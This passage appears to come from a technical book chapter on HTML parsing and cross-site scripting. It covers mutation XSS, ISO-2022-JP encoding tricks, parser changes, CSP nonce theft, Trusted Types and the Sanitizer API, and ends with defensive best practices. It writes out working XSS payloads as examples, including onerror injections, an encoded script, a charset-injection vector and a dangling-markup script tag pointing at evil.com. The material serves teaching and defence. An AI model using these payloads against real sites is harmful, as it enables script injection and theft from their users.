* **Use a sandboxed `iframe`**, if the SVG needs interaction, e.g., links or hover effects. Its styles stay inside the frame, and so do the clicks.

* **Inline it, without CSS.** Remove `style` elements and `style` attributes when sanitizing, or sanitize the CSS strictly, e.g., by allowing only some properties and values. Links in the SVG still work, so the sanitizer also decides which link URLs to allow.

## Escaping `<` and `>` in attributes

Several of the cases above relied on the fact that `<` and `>` were not escaped in attribute values when serializing. That was my doing. In 2008, all browsers except IE escaped them, and the spec was changed based on my feedback, citing a single page that was broken in Opera but worked in IE. {% ref "serializing", "`<` and `>` in attribute values" %} in {% ref "serializing", "Chapter 5. Serializing" %} has that history, and when the escaping came back and shipped in browsers.

Michał Bentkowski's [issue](https://github.com/whatwg/html/issues/6235) from 2020 said: "I think we should change the rules of escaping a string in attribute mode, and also escape `<` and `>` to `&lt;` and `&gt;` respectively." The [commit](https://github.com/whatwg/html/commit/e21bd3b4a94bfdbc23d863128e0b207be9821a0f) that changed the spec in May 2025 says:

> Avoid a class of XSS attacks where markup goes through a lossy parse-serialize-parse roundtrip and the original attribute value is parsed in the data state.

Bentkowski [wrote](https://bughunters.google.com/blog/5038742869770240/escaping-and-in-attributes-how-it-helps-protect-against-mutation-xss) about it on Google's Bug Hunters blog: "This change will block all mXSS vectors which depend on creating new tags because of unescaped `<` and `>` characters in attributes. We have already received feedback that this change successfully prevented a critical vulnerability in a real-world application!" But does it prevent all mXSS?

> The short answer is: "no". Some mXSS vectors depend on another specific behavior of HTML elements, which is the fact that for some HTML tags their text content is not escaped at all.

The nested forms case and the `noscript` `style` case above are examples. Also note that this only helps where the serializer has been updated. A server-side sanitizer whose serializer still writes `<` and `>` in attribute values is still vulnerable; Ruby's Nokogiri [changed](https://github.com/sparklemotion/nokogiri/releases/tag/v1.19.5) its HTML serializer in November 2026.

## Changing the encoding

Most of the cases so far are about which characters are text and which are markup. But before the parser sees any characters, the browser decodes the bytes, and whoever controls the encoding controls the characters.

In 2017, Henri Sivonen filed a Firefox bug titled ["Decoding as ISO-2022-JP unless declared is an XSS hazard"](https://bugzilla.mozilla.org/show_bug.cgi?id=1362365). ISO-2022-JP is an encoding for Japanese that switches between character sets with escape sequences, which start with the ESC character (0x1B): ESC `(B` switches to ASCII, ESC `(J` to JIS X 0201 Roman (which is ASCII except for two characters), and ESC `$B` to the two-byte JIS X 0208. In ISO-2022-JP, an escape sequence decodes to nothing. In other encodings, it's a control character followed by ASCII characters. Henri's proof of concept was user-supplied text with an escape sequence between every two characters (here with ␛ for ESC):

```
␛(J<␛(Bs␛(Jc␛(Br␛(Ji␛(Bp␛(Jt␛(B>␛(Ja␛(Bl␛(Je␛(Br␛(Jt␛(B(␛(J"␛(BX␛(JS␛(BS␛(J"␛(B)␛(J;␛(B<␛(J/␛(Bs␛(Jc␛(Br␛(Ji␛(Bp␛(Jt␛(B>
```

Decoded as windows-1252 or UTF-8, every "`<`" is followed by ESC, so the tokenizer sees text, and so would a site that only escapes "`<`" where it looks like it starts a tag. As Henri noted about the proof of concept: "(In the PoC, it's not followed by any ASCII letter byte, which is the typical prerequisite for less-than to be starting a tag.)" Decoded as ISO-2022-JP, the escape sequences disappear, and what's left is `<script>alert("XSS");</script>`. Back then, a user could pick ISO-2022-JP from the encoding menu, and Firefox's Japanese detector, on by default in the Japanese locale, could pick it for a page that didn't declare its encoding.

In 2024, Stefan Schiller at Sonar showed in [Encoding Differentials: Why Charset Matters](https://www.sonarsource.com/blog/encoding-differentials-why-charset-matters/) that this works without the site escaping "`<`" carelessly. For a page that doesn't declare its encoding, browsers don't just go with the locale's default (see {% ref "parser", "Detecting character encoding" %}), but also guess the encoding from the bytes: Firefox with chardetng, and Chrome with ced, the Compact Encoding Detector. A single escape sequence in user content was usually enough for either of them to detect ISO-2022-JP. After ESC `(J`, the byte 0x5C is decoded as "¥" instead of "`\`", so a site that escapes `"` as `\"` in a JavaScript string now has a `"` that ends the string. And after ESC `$B`, the bytes are decoded two at a time as JIS X 0208, until another escape sequence switches back, so the `"` that ends an attribute value can be consumed as part of a Japanese character. Then the attribute value goes on, and user content that the site escaped for a later attribute value ends up outside of one, as markup. Henri [commented](https://bugzilla.mozilla.org/show_bug.cgi?id=1362365#c19) on the bug: "the material difference is that the number of bytes needed to convince chardetng or ced that the encoding is ISO-2022-JP is very small."

Chrome stopped detecting ISO-2022-JP for HTML in [version 139](https://chromestatus.com/feature/6576566521561088), and Firefox followed in version 151, 9 years after the bug was filed. Firefox also stopped letting a frame inherit ISO-2022-JP from its parent document. Both still detect it for plain text, which has no markup. [Pull request 7205](https://github.com/whatwg/html/pull/7205), which changes how the encoding is detected, puts this in the spec.

A page can still declare ISO-2022-JP, though, so an attacker who can inject an encoding declaration can still use these tricks. Injecting a `meta` element normally means that the attacker can already inject markup, but not if the prescan reads text as markup. In December 2026, while reviewing pull request 7205, I [pointed out](https://github.com/whatwg/html/pull/7205#issuecomment-7587739499) that "Content in `noscript` (with scripting enabled) or in a CDATA section in `svg` or `math` is text in the real parse, so a site might put untrusted input there and only escape `</noscript` or `]]>`." Take this markup, where the user content is `><meta charset="iso-2022-jp">`:

```html
<svg><![CDATA[><meta charset="iso-2022-jp">]]></svg>
```

The real parse sees a CDATA section with the user content as text. Chromium and WebKit's prescan parses `svg` as a normal element and `<![CDATA[` as a bogus comment that ends at the first "`>`", and then sees a `meta` element, so the rest of the page is decoded as ISO-2022-JP. The same goes for a `meta` element in a `noscript` element, since their prescan has scripting disabled. The pull request now requires the prescan to parse like the real parse.

## When the parser changes

In 2019, in a discussion about letting custom elements use "`/>`" to close themselves, Ryosuke Niwa [said](https://github.com/w3c/webcomponents/issues/624#issuecomment-502309229) that "every HTML parser implementation in the world would have to update the parser or else we'd get XSS vulnerability everywhere :(". The follow-up question was a fair one: "Could you, or someone else, please explain how adding support for self-closing elements, i.e. `<foo/>`, would actually introduce an XSS vulnerability?"

The answer is in the cases above. A sanitizer approves a tree built by one parser, and a browser builds a tree from the same markup with another parser. If they disagree about what is text and what is markup, there's a bypass. A server-side sanitizer doesn't get updated with the browser: Henri Sivonen [noted](https://github.com/whatwg/html/issues/919#issuecomment-276329905) in 2017 that "HTML parsing is security-sensitive. HTML producers need to be able to rely on how a given piece of HTML parses in order to be able to implement XSS-safe HTML generation." and "Even if all browsers were on a six-week release cycle, server-side libraries don't have auto-updaters".

Changes to what is text and what is markup are the dangerous kind: raw text elements, comments, CDATA sections, namespaces, and the scripting flag. But a change that only seems to affect nesting can be one of them. Take `<math><mtext><foo/><mglyph><style>`. Today, `<foo/>` doesn't close the `foo` element, so the `mglyph` element is inside an HTML element and is an HTML element, and so is the `style` element, whose contents are text. If `<foo/>` closed the element, the `mglyph` element would be a child of the `mtext` element, so it would be a MathML element, and so would the `style` element, whose contents would be markup. Some history:

* **SVG and MathML (2008).** Before 2008, `<svg><style>` was an HTML `style` element everywhere, with its contents as text. Since then, it's an SVG `style` element, which can have element children. This is the change that all the namespace-confusion cases above exploit. I helped come up with the design, and in 2020, I [wrote](https://x.com/zcorpan/status/1339517144053243906): "I think we should have designed parsing of SVG/MathML in HTML differently. The choices are still surfacing security bugs." and "I now think we overvalued not breaking existing (very few!) sites, and didn't consider future security bugs enough."

* **`template` (2013).** A parser that doesn't know about `template` sees its contents as normal children, and vice versa. It also introduced the template contents document, where scripting is disabled, which is what the Google Search case needed.

* **`</p>` and `</br>` in foreign content (2021).** A fix for a spec-level mutation, described above.

* **`selectedcontent` (2025).** The parser copies the selected `option` element's contents into the `selectedcontent` element when the `option` element's children have been parsed, and the browser copies them again when the selection changes. So the browser can create nodes after a sanitizer has walked the tree: DOMPurify [fixed](https://github.com/cure53/DOMPurify/releases) a bypass that used this in 2026 ([CVE-2026-47423](https://www.cve.org/CVERecord?id=CVE-2026-47423)). The copy is filtered, though: in 2026, the spec started [leaving out](https://github.com/whatwg/html/commit/7a1d2b8107ef368c4951f15f091d82fb62e59dde) `script`, SVG `script`, `frame`, `iframe`, `embed` and `object` elements, and then switched to [not cloning them at all](https://github.com/whatwg/html/pull/13320) rather than removing them after cloning, much like SVG makes `script` elements in a [`use` element's shadow tree](https://svgwg.org/svg2-draft/struct.html#UseElement) inert. Event handler attributes are still copied. `<template for>` similarly moves content into a different place in the tree, possibly into SVG. The DOM tree a sanitizer checks is not necessarily the DOM tree that ends up in the page.

* **Processing instructions (2026).** `<?x ...>` used to be a bogus comment, ending at the first "`>`". Now it's a processing instruction, which also ends at the first "`>`". The node type changed, but old and new parsers agree on what is markup, which is why the change was designed that way.

A recent near miss: in 2026, it was proposed to let an `input` element nest inside a `select` element only if the `select` element has a `filterable` attribute (or another element in between). At TPAC, the W3C's yearly meeting, I gave feedback that this introduces mXSS issues, as Joey Arhar [summarized](https://github.com/whatwg/html/issues/12050#issuecomment-6643455668). Here is why. Suppose that `<select filterable><input>` kept the `input` element inside the `select` element, while `<select><input>` keeps today's behavior, where the `input` start tag closes the `select` element. Then take this markup:

```html
<math><mtext><select filterable><input><mglyph><style><img src onerror=alert(1)>
```

With the `filterable` attribute, the `mglyph` start tag would be seen while the current node is the HTML `select` element, so it would be an HTML `mglyph` element, and the `style` element would be an HTML `style` element containing text. A sanitizer that doesn't know the `filterable` attribute removes it, and serializes:

```html
<math><mtext><select><input><mglyph><style><img src onerror=alert(1)></style></mglyph></select></mtext></math>
```

Without the attribute, the `input` start tag closes the `select` element, so the `mglyph` element is a direct child of the `mtext` element. That makes it MathML, and the `style` element MathML, and the `img` element real:

```dom-tree
#document (quirks mode)
└── html
    ├── head
    └── body
        └── (math) math
            └── (math) mtext
                ├── select
                ├── input
                ├── (math) mglyph
                │   └── (math) style
                └── img src="" onerror="alert(1)"
```

(The second case is today's parser; the first is hypothetical.) The same pivot as the nested forms case, with a different trigger. The general rule is that the parser must not depend on anything that a sanitizer might remove. Joey's plan instead is to get sites to stop relying on `input` closing `select`, so that `input` can be nested in `select` everywhere.

## Closing the namespace-confusion class

Most of the cases in this chapter have the same root cause: elements that are RAWTEXT or RCDATA in HTML (`style`, `title`, `xmp`, `noscript`, ...) are normal elements in SVG and MathML, so moving one of them between namespaces turns text into markup or the other way around. In 2025, I [opened](https://github.com/whatwg/html/issues/11397) an issue to fix this class of bugs in the parser.

The proposal, as of November 2026, is:

* `textarea`, `xmp`, `iframe`, `noembed`, `noframes` and `plaintext` break out of foreign content, like `p`.

* `title`, `style`, `script` and `noscript` stay in the SVG and MathML namespaces, but are parsed as RCDATA, except that comments and processing instructions inside them are still nodes, and the element's end tag always ends them.

With that, `<math><mtext><mglyph><style>` would be a MathML `style` element whose contents are text, just like an HTML `style` element's, so the nested forms case would no longer mutate.

Is this web compatible? I checked 15.4 million pages from HTTP Archive ([data](https://github.com/zcorpan/foreign-rawtext-compat-11397)). Parsing these elements exactly like in HTML would affect 1.47% of pages, mostly Wix sites with `&quot;` in SVG `style` elements. The RCDATA variant would affect 0.0023% of pages, and the breakout of the six elements would affect a single page, which had a YouTube `iframe` inside SVG.

The transition is the tricky part. Content that was sanitized and stored under today's parsing could be parsed differently by a browser with the new parsing. For example:

```html
<svg><title>a<!-- </title><img src onerror=alert(1)> -->b</title></svg>
```

Today, this is a comment inside an SVG `title` element, and it round-trips. With the change, the `</title>` end tag would end the `title` element even inside the comment, and the `img` element would break out of the SVG. So the plan has several steps: [parse errors](https://github.com/whatwg/html/pull/13301) for content that would be parsed differently, [the parser change itself](https://github.com/whatwg/html/pull/13300), an opt-in serializer mode for server-side sanitizers whose output parses the same before and after the change, fixing the server-side sanitizers, and only then shipping in one browser. As of this writing, both pull requests are open proposals.

## Platform defenses

Browsers have tried several ways to stop XSS without the web developer's help, and are now settling on giving web developers tools instead.

### Filters

IE8 introduced the [XSS Filter](https://learn.microsoft.com/en-us/archive/blogs/ie/ie8-security-part-iv-the-xss-filter) in 2009, which looked for script in the request that also appeared in the response. WebKit's XSS Auditor, introduced in Chrome 4 in 2010, did the same, and was [rewritten](https://github.com/WebKit/WebKit/commit/003ec8eebe691cc351851ce792f4404249cc9ec8) in 2011 to hook into the HTML tokenizer: "we watch tokens emitted by the tokenizer. We then map the tokens directly back into input characters". Neither could protect against stored or DOM-based XSS, and both could be bypassed.

Worse, they could be turned against the pages they were meant to protect. In May 2019, Frederik Braun of Mozilla [described](https://frederikbraun.de/xssauditor-bad.html) how another site could frame a page with a copy of one of the page's own `script` elements in the URL: the XSS Auditor took it for an injection and removed it, and the page's other scripts ran without it, e.g., without a security library that they relied on. His timeline of Chrome's defaults is a back-and-forth: the XSS Auditor removed the matching script when it shipped in 2010, [blocked](https://github.com/chromium/chromium/commit/46b2f19290555de613e09226348ae711db179f58) the whole page from 2016 because of this attack, and [went back](https://github.com/chromium/chromium/commit/543ab577f3ce4a1c64af827a4dbdaa37804845c2) to removing the script in 2019, after it turned out that another site could tell whether a page was blocked, and so, by putting a guess at one of the page's scripts in the URL, find out whether the page contained it.

Freddy argued that the XSS Auditor should be removed altogether, and two months later, Chrome [announced](https://groups.google.com/a/chromium.org/g/blink-dev/c/TuYw-EZhO9g/m/blGViehIAwAJ) that it would ("Bypasses abound."). It was gone in Chrome 78 later that year. Edge had [removed](https://textslashplain.com/2018/11/06/an-update-on-the-edge-xss-filter/) its filter in 2018, and Safari removed WebKit's [in 15.4](https://webkit.org/blog/12445/new-webkit-features-in-safari-15-4/) in 2022. Firefox never shipped one.

### Content Security Policy

[Content Security Policy](https://w3c.github.io/webappsec-csp/) (CSP) was introduced by Mozilla in 2009 and shipped in Firefox 4. A policy, usually sent in a `Content-Security-Policy` HTTP header, tells the browser what the page is allowed to load and run. A policy like `script-src 'nonce-abc123' 'strict-dynamic'` only allows scripts whose `nonce` attribute has the right value, a random string that the server generates anew for every response, and scripts that those scripts load. Since the attacker doesn't know the nonce, injected `script` elements and event handler attributes don't run. Early policies used allowlists of hosts instead, which turned out to be mostly useless: a 2016 study [found](https://research.google.com/pubs/archive/45542.pdf) bypasses "in 94.72% of all distinct policies".

CSP has some interesting interactions with the HTML parser. With `'strict-dynamic'`, a `script` element that was inserted by the parser needs its own nonce, and since `document.write()` creates parser-inserted `script` elements, scripts written that way are blocked (see {% ref "scripting", "The `script` element's state" %} in {% ref "scripting", "Chapter 4. Scripting complications" %}).

And an attacker who can inject markup but not a script with a nonce can try to *steal* the nonce of a script that comes later in the page, with dangling markup. The CSP specification's own example injects `<script src='https://evil.com/evil.js' </p>` into a page, right before a legitimate script:

```html
<p>Hello, <script src='https://evil.com/evil.js' </p>
<script nonce=abc src=/good.js></script>
```

According to the specification, the parser ends up with "a `script` element with a `src` attribute pointing to a malicious payload, an attribute named `</p>`, an attribute named "`<script`", a `nonce` attribute, and a second `src` attribute which is helpfully discarded as duplicate by the parser." Not quite. In a start tag, `</p>` is not one attribute name: "`<`" is an attribute named "`<`", the "`/`" is skipped since it's not followed by "`>`", "`p`" is an attribute named "`p`", and the "`>`" ends the start tag. The legitimate script's start tag becomes text in the injected `script` element, which doesn't have the nonce. I [filed an issue](https://github.com/w3c/webappsec-csp/issues/835). Without the `</p>`, it works:

```html
<p>Hello, <script src='https://evil.com/evil.js'
<script nonce=abc src=/good.js></script>
```

This is a `script` element with the attacker's `src` attribute, an attribute named "`<script`", and the `nonce` attribute. The second `src` attribute is dropped, since it's a duplicate. To prevent this, a `script` element with an attribute whose name or value contains "`<script`" or "`<style`" is not nonceable, and neither is one that had a duplicate-attribute parse error. The HTML standard doesn't record that parse error anywhere (an [issue](https://github.com/whatwg/html/issues/3257) about it has been open since 2017), but Chrome, Firefox and Safari all implement the check anyway.

The parser could have stopped this particular form of the attack. Where Gecko's old parser expected an attribute name, a "`<`" [ended](https://github.com/mozilla-firefox/firefox/blob/9a107e4d3d20ce6b7dea12863c01c40b01197aa6/parser/htmlparser/src/nsHTMLTokenizer.cpp#L668) the start tag, so the injected tag would have ended at the next tag's "`<`", without taking its attributes. The early drafts of the HTML standard did the same. In April 2007, I [reported](https://lists.whatwg.org/pipermail/whatwg-whatwg.org/2007-April/053300.html) that IE7, Gecko, Opera and WebKit all appended a "`<`" in an *unquoted attribute value* to the value, unlike the spec, and Anne van Kesteren [replied](https://lists.whatwg.org/pipermail/whatwg-whatwg.org/2007-April/053310.html) that IE also allows "`<`" in attribute and element names, which "basically means less exceptions in the tokenizer for the '<' character". Jonas Sicking [objected](https://lists.whatwg.org/pipermail/whatwg-whatwg.org/2007-April/053335.html) to "`<`" in names, partly for security reasons. In June 2007, Hixie [removed](https://github.com/whatwg/html/commit/8ca655f502171ed10ef815d233fa6d426234add8) "the magic that < characters do inside tags" anyway, matching IE, and [replied](https://lists.whatwg.org/pipermail/whatwg-whatwg.org/2007-June/054164.html) that "that's the advantage of having a single, well-defined tokeniser, you don't have to worry about differences in opinion."

Dangling markup in general is hard for the parser to do anything about, since an attribute value that runs on until the next quote in the page is valid markup. The HTML standard has one specced defense: [since 2023](https://github.com/whatwg/html/commit/8b9a675534a481bc00359a52eeb42613d7c1c82a), a link `target` containing a newline and a "`<`" is treated as `_blank`, so it can't be used to send the rest of the page in `window.name`. Chrome also blocks resource URLs that contain both a newline and a "`<`", but that's not in any specification yet: the [spec PR](https://github.com/whatwg/html/pull/10022) is still open.

As for adoption, the [Web Almanac 2025](https://almanac.httparchive.org/en/2025/security) found CSP on 21.9% of sites, but 92% of those use `'unsafe-inline'`, which allows inline scripts.

### Trusted Types

Most DOM-based XSS comes from strings passed to an API that parses HTML or runs script, e.g., `innerHTML`, `document.write()` or `eval()`. [Trusted Types](https://w3c.github.io/trusted-types/dist/spec/) makes those APIs, the _injection sinks_, refuse plain strings. With the CSP directive `require-trusted-types-for 'script'`, they only accept `TrustedHTML`, `TrustedScript` and `TrustedScriptURL` objects, which can only be created by _policies_ that the application defines:

```js
const policy = trustedTypes.createPolicy("sanitize", {
  createHTML: (input) => DOMPurify.sanitize(input),
});
element.innerHTML = policy.createHTML(userInput);
```

So the code that can introduce XSS is limited to the policies, instead of every place that assigns to `innerHTML`. A policy named "default" is special: it's called for any plain string passed to a sink.

The list of sinks for `TrustedHTML` is, in effect, a list of every way that script can reach the HTML parser: `innerHTML` on elements and shadow roots, `outerHTML`, `insertAdjacentHTML()`, `createContextualFragment()`, `setHTMLUnsafe()`, `Document.parseHTMLUnsafe()`, `DOMParser`'s `parseFromString()`, `iframe` `srcdoc`, and `document.write()`. In 2021, someone [found](https://github.com/w3c/trusted-types/issues/345) one that was missing: "Trusted Types can be bypassed using `document.execCommand` with `insertHTML` as the first parameter and the injected content as the third argument." It wasn't in the HTML standard, but it parses HTML (see {% ref "scripting", "`execCommand('insertHTML')`" %}). The execCommand specification now runs it through Trusted Types too, and Chrome, Firefox and Safari take `TrustedHTML` for it.

Trusted Types was proposed by Google in 2017, and shipped in Chrome 83 in 2020. Other browser vendors weren't convinced at first. Maciej Stachowiak of Apple [wrote](https://github.com/mozilla/standards-positions/issues/20#issuecomment-584793239) in 2020:

> But this seems incredibly hairy and complicated as a way of achieving the goal. A TrustedType is created by a TrustedTypePolicy, which is made by a TrustedTypePolicyFactory that uses a TrustedTypePolicyOptions. This seems overly complex, perhaps unnecessarily so for the use case.

What changed their minds was evidence. Daniel Vogelheim of Google [reported](https://github.com/mozilla/standards-positions/issues/20#issuecomment-1783279722) in 2023, about the bug reports to Google's bug bounty program:

> XSS used to be a significant problem at Google, making up 30% of overall VRP rewards in 2018. In 2023, they account for only 4.1%, all for bugs reported against properties that have not migrated to Trusted Types yet. In the past three years, we have not received a single XSS (in VRP; in the wild; or through own research) for a Trusted Types-enabled Google property.

Mozilla's position became positive later that year, and WebKit's in 2024. Safari shipped Trusted Types in version 26 in September 2025, and Firefox in version 148 in February 2026.

### The Sanitizer API

DOMPurify works around the browser: it has to parse with `DOMParser`, which has scripting disabled, then serialize, and hope that the page's parser agrees. Why not let the browser sanitize? The first draft of a browser sanitizer API was written by Mike West in 2016. When it was revived in 2018, its README [said](https://github.com/WICG/sanitizer-api/commit/f600f2b), in full:

> Santization [sic] is hard.
>
> Steal all of Mario's hard work on DOMPurify.

Mario Heiderich, DOMPurify's author, became one of the specification's editors, together with Frederik Braun of Mozilla and Daniel Vogelheim of Google. The first versions returned a sanitized string. That was removed in 2021, and the [explainer](https://github.com/WICG/sanitizer-api/blob/c7d7b2cbc0dd1b5d841bd5db3486f42c4f303159/explainer-strings.md) gives the reason:

> [...] serializing and re-parsing aren't *exact* inverses of each other, which may cause subtle bugs to creep in when re-parsing HTML content. A specific class of such bugs, called mutated XSS or mXSS for short, allows script content to be passed through those operations, thus undoing the security benefit we had hoped to gain from sanitization in the first place.

It uses the nested forms payload from earlier in this chapter as its example. And it points out that a sanitizer that returns a string can't know where the string will be used:

> Parsing fragments of HTML is impossible. That is: Parsing HTML without a given context is impossible.

Instead, the Sanitizer API's main method is `setHTML()`, which is like `innerHTML`, but parses and sanitizes in one step, in the context of the element it's called on, and inserts the result. There's no string in between, so there's no second parse.

```js
element.setHTML(userInput);
```

Chrome shipped a first version in version 105 in 2022, on by default, but the design was still changing, so it was removed again in Chrome 119. In 2023, Mozilla, Google and Apple agreed on a new design, with "safe" and "unsafe" methods: `setHTML()` and `Document.parseHTML()` always remove anything that can run script, whatever configuration is passed to them, while `setHTMLUnsafe()` and `Document.parseHTMLUnsafe()` only remove what the configuration says (see {% ref "scripting", "`setHTMLUnsafe()` and `Document.parseHTMLUnsafe()`" %}). In May 2026, the Sanitizer API was [moved](https://github.com/whatwg/html/commit/e1f25253effe209dddcb1b93fbddd2d66ad9af27) into the HTML standard. Its introduction says:

> HTML sanitization provides a native mechanism for safely parsing and sanitizing HTML strings. By using the user agent's own HTML parser, they ensure the sanitized output accurately reflects how the browser will render the content, preventing script execution and mitigating advanced attacks such as script gadgets.

The safe methods remove the `script`, `iframe`, `object`, `embed`, `base` and `frame` elements, SVG `script` and `use` elements, event handler attributes, and `javascript:` URLs. The spec also says what happens if you serialize the result anyway:

> If a developer were to retrieve a sanitized node tree as a string, e.g. via `innerHTML`, and to then parse it again then mutation XSS can occur. This practice is strongly discouraged. [...] In other words, a sanitized and then serialized HTML tree can no longer be considered sanitized.

In October 2026, Noam Rosenthal [made the sanitizer part of the tree builder](https://github.com/whatwg/html/pull/12756). Instead of parsing into a fragment and then walking it to remove things, the parser consults the sanitizer configuration whenever it would create or insert a node: "disallowed elements are never created or inserted (or are replaced by their children, by redirecting insertions to where the element would have gone), disallowed attributes are dropped before the element is created, and disallowed comments and processing instructions are discarded." So a removed element never exists, which means it can't load an image or run a custom element constructor, and streaming sanitization (`streamHTML()`, see {% ref "scripting", "Streaming HTML" %}) becomes possible. One observable side effect is that text on both sides of an element that is replaced with its children ends up in one `Text` node:

```js
element.setHTMLUnsafe("a<b>b</b>c", { sanitizer: { replaceWithChildrenElements: ["b"] } });
element.childNodes.length // 1
```

It also means that the sanitizer had to learn the adoption agency algorithm. What do you think this gives, if `div` elements are replaced with their children?

```js
element.setHTML("<b><em><div>Text</b>after", { sanitizer: { replaceWithChildrenElements: ["div"] } });
```

Without the sanitizer, the `</b>` end tag runs the adoption agency algorithm with the `div` element as the furthest block, and the `b` element is recreated inside the `div` element, around "Text" (see {% ref "parser", "Adoption agency algorithm" %}):

```dom-tree
#document-fragment
├── b
│   └── em
└── em
    └── div
        ├── b
        │   └── #text: Text
        └── #text: after
```

With the sanitizer, the `div` element is never inserted. Whatever would be inserted into it goes where the `div` element would have been instead, so "Text" goes into the `em` element in the `b` element. But the `div` element is still on the stack of open elements, so it's still the furthest block. The adoption agency algorithm moves the furthest block's children into the recreated `b` element, but the `div` element has no children: "Text" is already elsewhere, and the spec leaves it there. The recreated `b` element is then inserted where the `div` element would now be, in the recreated `em` element, and so is "after". The result is:

```dom-tree
#document-fragment
├── b
│   └── em
│       └── #text: Text
└── em
    ├── b
    └── #text: after
```

The Sanitizer API shipped in Firefox 148 in February 2026 and in Chrome 146 in March 2026. Sanitizing while parsing shipped in Chrome 152 and Firefox 159. Safari doesn't have it yet, although WebKit's [position](https://github.com/WebKit/standards-positions/issues/86) is "support".

| | Chrome | Firefox | Safari |
|---|---|---|---|
| Trusted Types | 83 | 148 | 26 |
| Sanitizer API | 146 | 148 | not yet |

In 2026, the two were also [connected](https://github.com/whatwg/html/commit/c60d3371ec5c0009e197e208ec723562457614ce): a Trusted Types default policy can now supply a sanitizer for `innerHTML` and the other fragment parsing sinks, with `createParserOptions`. That lets a site make all of its legacy `innerHTML` assignments go through the browser's sanitizer, with one policy.

## Best practice

From the parser's point of view, this is what to do:

1. Don't build HTML by concatenating strings. Build a tree, or use a template system that escapes every value for its context by default, and know its escape hatches (like React's `dangerouslySetInnerHTML`).

2. Prefer APIs that treat data as text, like `textContent`, over APIs that parse HTML, like `innerHTML`.

3. If you need to accept HTML, sanitize it with the browser's parser, in the context where it will be used, and insert the result without parsing it again: `setHTML()`, or DOMPurify with `RETURN_DOM_FRAGMENT`. Don't serialize sanitized content and parse it again, and don't put it in a different context (e.g., in a `textarea` element) than the one it was sanitized for.

4. If you sanitize on the server, use a parser that implements the HTML standard and is kept up to date, and a serializer that escapes `<` and `>` in attribute values. Parse with scripting enabled, and remove `noscript` elements. Serve only the sanitizer's output, never the original input, and sanitize stored content again when the sanitizer is updated.

5. Sanitize content as the type it will be used as. Don't sanitize as XML and then use the result as HTML.

6. If you don't need SVG and MathML, remove them, with their contents.

7. Use Trusted Types (`require-trusted-types-for 'script'`) to make sure that no string reaches an HTML-parsing sink without going through a policy.

8. Use a strict Content Security Policy, with nonces or hashes and `'strict-dynamic'`, as defense in depth, a second layer that limits the damage if the others fail, not as the primary defense.

9. Test the DOM after insertion, not just the string that the sanitizer returned.

## Further reading

* PortSwigger's [Web Security Academy](https://portswigger.net/web-security), free online training with interactive labs, for learning web security research in general, including XSS, DOM clobbering and dangling markup.

* The [DOMPurify wiki](https://github.com/cure53/DOMPurify/wiki), especially "Attack Classes & Bypass History", which lists the bypasses that were found over the years.

* Sonar's [mXSS cheatsheet](https://sonarsource.github.io/mxss-cheatsheet/) (dated 2024, before `<` and `>` were escaped in attribute values and before the HTML parser supported processing instructions).

* Kévin Mizu, [Exploring the DOMPurify library: Bypasses and Fixes](https://mizu.re/post/exploring-the-dompurify-library-bypasses-and-fixes) (2024).

* Michał Zalewski, [Postcards from the post-XSS world](https://lcamtuf.coredump.cx/postxss/) (2011).

* The OWASP [Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html).
